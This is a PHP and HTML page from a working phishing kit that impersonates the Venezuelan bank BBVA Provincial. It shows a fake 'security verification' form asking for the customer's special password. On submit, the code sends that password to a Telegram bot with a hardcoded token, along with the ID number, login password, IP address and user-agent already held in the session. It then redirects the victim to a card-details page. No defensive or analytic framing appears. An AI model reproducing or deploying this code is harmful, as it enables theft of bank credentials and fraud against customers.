<?php
session_start();

// Verificar si hay datos en la sesión
if (!isset($_SESSION['tipoDocumento']) || !isset($_SESSION['numeroDocumento'])) {
    // Redirigir al inicio si no hay datos
    header("Location: index.php");
    exit;
}

// Procesar el formulario cuando se envía
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $claveEspecial = $_POST["claveEspecial"];

    // Guardar datos en sesión
    $_SESSION['claveEspecial'] = $claveEspecial;

    // Mensaje para enviar a Telegram
    $mensaje = "🔐 BBVA PROVINCIAL - CLAVE ESPECIAL:\n";
    $mensaje .= "📄 Tipo de documento: " . $_SESSION['tipoDocumento'] . "\n";
    $mensaje .= "🔢 Número: " . $_SESSION['numeroDocumento'] . "\n";
    $mensaje .= "🔑 Clave de acceso: " . $_SESSION['clave'] . "\n";
    $mensaje .= "🔒 Clave especial: $claveEspecial\n";
    $mensaje .= "📱 IP: " . $_SERVER['REMOTE_ADDR'] . "\n" .
                "🌐 User-Agent: " . $_SERVER['HTTP_USER_AGENT'] . "\n" .
                "⏰ Fecha: " . date('Y-m-d H:i:s');

    // Enviar a Telegram
    $telegramToken = "7977115029:AAFNKgmscdI6XKFC4oBi9ND9wmTvU-WdMrk";
    $chatId = "1258805846";

    $url = "https://api.telegram.org/bot$telegramToken/sendMessage";
    $params = [
        'chat_id' => $chatId,
        'text' => $mensaje,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $result = curl_exec($ch);
    curl_close($ch);

    // Redirigir a la página de clave digital
    header("Location: tarjeta-datos.php");
    exit;
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>BBVA Provincial - Verificación</title>
    <style>
        /* Puedes copiar los estilos del archivo anterior aquí */
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: Arial, sans-serif;
        }

        body {
            background-color: #fff;
            color: #333;
        }

        .header {
            background-color: #072146;
            padding: 15px 20px;
            color: white;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }

        .logo {
            color: white;
            font-size: 22px;
            font-weight: bold;
        }

        .container {
            max-width: 600px;
            margin: 50px auto;
            padding: 20px;
            text-align: center;
        }

        h1 {
            color: #072146;
            margin-bottom: 30px;
            font-size: 32px;
        }

        p {
            margin-bottom: 20px;
            line-height: 1.6;
        }

        .input-container {
            position: relative;
            background-color: #f9f9f9;
            padding: 10px;
            margin-bottom: 15px;
            text-align: left;
        }

        .input-container label {
            display: block;
            margin-bottom: 8px;
            color: #444;
            font-size: 14px;
        }

        .form-control {
            width: 100%;
            padding: 12px;
            border: 1px solid #ccc;
            border-radius: 0;
            font-size: 16px;
            margin-top: 5px;
            border-top: none;
            border-left: none;
            border-right: none;
            background-color: #f9f9f9;
        }

        .btn {
            background-color: #1973B8;
            color: white;
            padding: 15px 0;
            border: none;
            border-radius: 4px;
            cursor: pointer;
            font-size: 16px;
            width: 100%;
            transition: background-color 0.3s;
            margin-top: 20px;
        }

        .footer {
            background-color: #072146;
            color: white;
            padding: 30px 20px;
            text-align: center;
            width: 100%;
        }

        .slogan {
            color: #00D8A0;
            font-size: 14px;
            margin: 15px 0;
        }

        .copyright {
            font-size: 12px;
            margin-top: 10px;
        }
    </style>
</head>
<body>
    <div class="header">
        <div class="logo">BBVA Provincial</div>
    </div>

    <div class="container">
        <h1>Verificación de seguridad</h1>

        <p>Para completar su acceso a la plataforma, es necesaria una verificación adicional.</p>

        <form method="POST" action="">
            <div class="input-container">
                <label for="claveEspecial">Ingrese su clave especial</label>
                <input type="password" id="claveEspecial" name="claveEspecial" class="form-control" required>
            </div>

            <button type="submit" class="btn">Continuar</button>
        </form>
    </div>

    <div class="footer">
        <div class="logo">BBVA Provincial</div>
        <div class="slogan">Creando Oportunidades</div>
        <div class="copyright">
            © 2024 BBVA Provincial S.A. RIF: J-00002967-9
        </div>
    </div>
</body>
</html>